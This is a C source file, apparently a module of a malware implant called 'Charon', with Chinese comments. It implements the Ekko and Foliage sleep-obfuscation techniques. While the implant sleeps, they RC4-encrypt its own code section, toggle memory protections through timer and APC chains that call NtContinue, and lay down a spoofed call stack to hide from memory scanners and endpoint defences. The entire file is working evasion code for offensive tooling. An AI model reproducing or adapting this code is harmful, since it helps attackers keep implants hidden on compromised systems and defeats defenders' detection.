#include "SleepObf.h"
#include "Globals.h"
#include "Memory.h"
#include "StackSpoof.h"
#include "Syscalls.h"

/** @brief 加密休眠公共 5 阶段上下文（RW -> 加密 -> 休眠 -> 解密 -> RX） */
typedef struct _SLEEP_CIPHER_CHAIN {
    CONTEXT ProtRW;
    CONTEXT Encode;
    CONTEXT ToSleep;
    CONTEXT Decode;
    CONTEXT ProtRX;
} SLEEP_CIPHER_CHAIN;

/** @brief 生成每次休眠周期独立的 16 字节动态密钥（基于 TSC 与栈地址熵混合） */
static VOID GenerateEphemeralKey(BYTE keyBuf[16]) {
    DWORD64 state = __rdtsc() ^ (DWORD64)(ULONG_PTR)keyBuf ^ 0x9E3779B97F4A7C15ULL;
    for (DWORD i = 0; i < 2; i++) {
        state ^= state >> 12;
        state ^= state << 25;
        state ^= state >> 27;
        DWORD64 val = state * 0x2545F4914F6CDD1DULL;
        for (DWORD b = 0; b < 8; b++) {
            keyBuf[i * 8 + b] = (BYTE)((val >> (b * 8)) & 0xFF);
        }
    }
}

/** @brief 使用 volatile 擦除栈上的临时密钥缓冲 */
static VOID WipeKeyBuffer(volatile BYTE* buf, SIZE_T len) {
    for (SIZE_T i = 0; i < len; i++) {
        buf[i] = 0;
    }
}

/** @brief 基于基准上下文统一构造 5 阶段加解密休眠上下文链 */
static VOID InitSleepCipherChain(
    SLEEP_CIPHER_CHAIN* chain,
    const CONTEXT*      originCtx,
    DWORD               time,
    PUSTRING            textBuf,
    PUSTRING            keyBuf,
    PDWORD              protVal
) {
    MemCopy(&chain->ProtRW, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->Encode, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->ToSleep, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->Decode, originCtx, sizeof(CONTEXT));
    MemCopy(&chain->ProtRX, originCtx, sizeof(CONTEXT));

    chain->ProtRW.Rip = (DWORD64)(ULONG_PTR)API.VirtualProtect;
    chain->ProtRW.Rcx = (DWORD64)(ULONG_PTR)Text.addr;
    chain->ProtRW.Rdx = Text.size;
    chain->ProtRW.R8  = PAGE_READWRITE;
    chain->ProtRW.R9  = (DWORD64)(ULONG_PTR)protVal;

    chain->Encode.Rip = (DWORD64)(ULONG_PTR)API.SystemFunction032;
    chain->Encode.Rcx = (DWORD64)(ULONG_PTR)textBuf;
    chain->Encode.Rdx = (DWORD64)(ULONG_PTR)keyBuf;

    chain->ToSleep.Rip = (DWORD64)(ULONG_PTR)API.WaitForSingleObjectEx;
    chain->ToSleep.Rcx = (DWORD64)(LONG_PTR)-1;
    chain->ToSleep.Rdx = time;
    chain->ToSleep.R8  = FALSE;

    chain->Decode.Rip = (DWORD64)(ULONG_PTR)API.SystemFunction032;
    chain->Decode.Rcx = (DWORD64)(ULONG_PTR)textBuf;
    chain->Decode.Rdx = (DWORD64)(ULONG_PTR)keyBuf;

    chain->ProtRX.Rip = (DWORD64)(ULONG_PTR)API.VirtualProtect;
    chain->ProtRX.Rcx = (DWORD64)(ULONG_PTR)Text.addr;
    chain->ProtRX.Rdx = Text.size;
    chain->ProtRX.R8  = PAGE_EXECUTE_READ;
    chain->ProtRX.R9  = (DWORD64)(ULONG_PTR)protVal;
}

/** @brief Timer 回调函数：触发指定内核事件以同步上下文捕获或唤醒主线程 */
static VOID NTAPI EventSet(PVOID Parameter, BOOLEAN TimerOrWaitFired) {
    (VOID)TimerOrWaitFired;
    CHARON_NT(NtSetEvent)(Parameter, NULL);
}

/** @brief Ekko 策略：通过 TimerQueue + RtlCaptureContext + NtContinue 执行加密休眠 */
static VOID SleepObfEkko(DWORD time) {
    HANDLE hTimerQueue = NULL;
    HANDLE EvtWait     = NULL;
    HANDLE EvtAwake    = NULL;

    if (!NT_SUCCESS(API.RtlCreateTimerQueue(&hTimerQueue))) {
        return;
    }

    if (NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtWait, 0x1F0003, NULL, NotificationEvent, FALSE)) &&
        NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtAwake, 0x1F0003, NULL, NotificationEvent, FALSE))) {
        CONTEXT OriginCtx = { 0 };
        HANDLE  hTimer[8] = { 0 };

        if (NT_SUCCESS(API.RtlCreateTimer(
                hTimerQueue,
                &hTimer[0],
                (WAITORTIMERCALLBACK)(PVOID)API.RtlCaptureContext,
                &OriginCtx,
                0,
                0,
                0x00000020))) {
            API.RtlCreateTimer(hTimerQueue, &hTimer[1], EventSet, EvtWait, 50, 0, 0x0000000C);
            API.WaitForSingleObjectEx(EvtWait, 0xFFFFFFFF, FALSE);

            /* 预留 x64 函数调用返回地址槽位，使 NtContinue 恢复后栈帧对齐 */
            OriginCtx.Rsp -= 8;

            DWORD   ProtVal      = 0;
            BYTE    keyBytes[16] = { 0 };
            GenerateEphemeralKey(keyBytes);
            USTRING key = { 16, 16, keyBytes };
            USTRING t   = { Text.size, Text.size, Text.addr };

            SLEEP_CIPHER_CHAIN chain = { 0 };
            InitSleepCipherChain(&chain, &OriginCtx, time, &t, &key, &ProtVal);

            CONTEXT Awaking = { 0 };
            MemCopy(&Awaking, &OriginCtx, sizeof(CONTEXT));
            Awaking.Rip = (DWORD64)(ULONG_PTR)CHARON_NT(NtSetEvent);
            Awaking.Rcx = (DWORD64)(ULONG_PTR)EvtAwake;
            Awaking.Rdx = 0;

            PCONTEXT timerChain[6] = {
                &chain.ProtRW, &chain.Encode, &chain.ToSleep, &chain.Decode, &chain.ProtRX, &Awaking
            };

            for (DWORD i = 0; i < 6; i++) {
                API.RtlCreateTimer(
                    hTimerQueue,
                    &hTimer[i + 2],
                    (WAITORTIMERCALLBACK)(PVOID)API.NtContinue,
                    timerChain[i],
                    (i + 1) * 100,
                    0,
                    0x00000020);
            }

            API.WaitForSingleObjectEx(EvtAwake, 0xFFFFFFFF, FALSE);
            WipeKeyBuffer(keyBytes, sizeof(keyBytes));
        }
    }

    if (EvtWait) {
        CHARON_NT(NtClose)(EvtWait);
    }
    if (EvtAwake) {
        CHARON_NT(NtClose)(EvtAwake);
    }
    if (hTimerQueue) {
        API.RtlDeleteTimerQueueEx(hTimerQueue, (HANDLE)(LONG_PTR)-1);
    }
}

/** @brief 在独立栈缓冲顶部自底向上铺设 Moonwalk 合成栈帧链，返回对齐后的初始 RSP */
static DWORD64 BuildSpoofedSleepStack(PVOID stackBase, SIZE_T stackSize) {
    DWORD64 sp = ((DWORD64)(ULONG_PTR)stackBase + stackSize - 0x200) & ~0xFULL;

    if (*(volatile PVOID*)&g_SpoofConfig.GadJmpRbx == NULL) {
        InitSpoofConfig();
    }

    if (*(volatile PVOID*)&g_SpoofConfig.GadJmpRbx != NULL &&
        g_SpoofConfig.SleepRetGadget != NULL &&
        g_SpoofConfig.SleepFrameSize >= 0x28 &&
        (g_SpoofConfig.SleepFrameSize & 0xF) == 8) {
        SPOOF_FRAME frame1 = { g_SpoofConfig.Frame1RetAddr, g_SpoofConfig.Frame1Size };
        if (g_SpoofConfig.Frame1PoolCount > 0) {
            DWORD idx = (DWORD)(__rdtsc() % g_SpoofConfig.Frame1PoolCount);
            frame1 = g_SpoofConfig.Frame1Pool[idx];
        }

        /* 起始偏移设为 16n+8，使加上 NtTestAlert(8B) 与 SleepFrameSize(16k+8) 后最终 RSP % 16 == 8 */
        sp -= 8;

        /* 栈底 0 终止返回地址 -> RtlUserThreadStart -> BaseThreadInitThunk -> Frame1 -> NtTestAlert -> SleepRetGadget */
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = 0;

        sp -= g_SpoofConfig.RtlThreadSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)g_SpoofConfig.RtlThreadRet;

        sp -= g_SpoofConfig.BaseThreadSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)g_SpoofConfig.BaseThreadRet;

        sp -= frame1.FrameSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)frame1.RetAddr;

        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)API.NtTestAlert;

        sp -= g_SpoofConfig.SleepFrameSize;
        sp -= 8;
        *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)g_SpoofConfig.SleepRetGadget;
        return sp;
    }

    /* 回退：仅压入 NtTestAlert 返回地址 */
    sp -= 8;
    *(DWORD64*)(ULONG_PTR)sp = (DWORD64)(ULONG_PTR)API.NtTestAlert;
    return sp;
}

/** @brief Foliage 策略：通过挂起工作线程 + NtQueueApcThread + NtContinue 执行加密休眠 */
static VOID SleepObfFoliage(DWORD time) {
    HANDLE EvtSync = NULL;
    HANDLE hThread = NULL;

    if (!NT_SUCCESS(CHARON_NT(NtCreateEvent)(&EvtSync, 0x1F0003, NULL, NotificationEvent, FALSE))) {
        return;
    }

    if (!NT_SUCCESS(CHARON_NT(NtCreateThreadEx)(
            &hThread,
            0x1FFFFF,
            NULL,
            (HANDLE)(LONG_PTR)-1,
            (PVOID)(ULONG_PTR)API.NtTestAlert,
            NULL,
            THREAD_CREATE_FLAGS_CREATE_SUSPENDED,
            0,
            0,
            0,
            NULL))) {
        CHARON_NT(NtClose)(EvtSync);
        return;
    }

    PVOID apcStack = MemAlloc(0x10000);
    if (!apcStack) {
        CHARON_NT(NtClose)(hThread);
        CHARON_NT(NtClose)(EvtSync);
        return;
    }

    CONTEXT OriginCtx = { 0 };
    OriginCtx.ContextFlags = CONTEXT_FULL;

    if (NT_SUCCESS(CHARON_NT(NtGetContextThread)(hThread, &OriginCtx))) {
        /* 在独立 64KB 栈缓冲上铺设 Moonwalk 合成栈帧链，避免 LdrInitializeThunk 覆写并在休眠期隐藏调用链 */
        OriginCtx.Rsp = BuildSpoofedSleepStack(apcStack, 0x10000);

        DWORD   ProtVal      = 0;
        BYTE    keyBytes[16] = { 0 };
        GenerateEphemeralKey(keyBytes);
        USTRING key = { 16, 16, keyBytes };
        USTRING t   = { Text.size, Text.size, Text.addr };

        SLEEP_CIPHER_CHAIN chain = { 0 };
        InitSleepCipherChain(&chain, &OriginCtx, time, &t, &key, &ProtVal);

        CONTEXT CtxWait = { 0 };
        MemCopy(&CtxWait, &OriginCtx, sizeof(CONTEXT));
        CtxWait.Rip = (DWORD64)(ULONG_PTR)API.NtWaitForSingleObject;
        CtxWait.Rcx = (DWORD64)(ULONG_PTR)EvtSync;
        CtxWait.Rdx = FALSE;
        CtxWait.R8  = 0;

        CONTEXT CtxExit = { 0 };
        MemCopy(&CtxExit, &OriginCtx, sizeof(CONTEXT));
        CtxExit.Rip = (DWORD64)(ULONG_PTR)API.RtlExitUserThread;
        CtxExit.Rcx = 0;

        PCONTEXT apcChain[7] = {
            &CtxWait, &chain.ProtRW, &chain.Encode, &chain.ToSleep, &chain.Decode, &chain.ProtRX, &CtxExit
        };

        BOOLEAN queuedAll = TRUE;
        for (DWORD i = 0; i < 7; i++) {
            if (!NT_SUCCESS(CHARON_NT(NtQueueApcThread)(
                    hThread,
                    (PKNORMAL_ROUTINE)(PVOID)API.NtContinue,
                    apcChain[i],
                    NULL,
                    NULL))) {
                queuedAll = FALSE;
                break;
            }
        }

        if (queuedAll && NT_SUCCESS(CHARON_NT(NtAlertResumeThread)(hThread, NULL))) {
            CHARON_NT(NtSignalAndWaitForSingleObject)(EvtSync, hThread, FALSE, NULL);
        }

        WipeKeyBuffer(keyBytes, sizeof(keyBytes));
    }

    CHARON_NT(NtClose)(hThread);
    CHARON_NT(NtClose)(EvtSync);
    MemFree(&apcStack);
}

/**
 * @brief 按指定策略执行 .text 节加密休眠
 *
 * @details 先将 .text 节改为可读写并使用 SystemFunction032（RC4）加密，
 *          休眠指定毫秒后解密并恢复可执行权限，最后同步唤醒或退出。
 *
 * @param[in]  time    休眠时长（毫秒，小于 100 时直接返回）
 * @param[in]  method  睡眠混淆策略（SLEEP_OBF_EKKO | SLEEP_OBF_FOLIAGE）
 */
VOID SleepObf(DWORD time, SLEEP_OBF_METHOD method) {
    if (time < 100) {
        return;
    }

    switch (method) {
        case SLEEP_OBF_EKKO:
            SleepObfEkko(time);
            break;
        case SLEEP_OBF_FOLIAGE:
            SleepObfFoliage(time);
            break;
        default:
            break;
    }
}
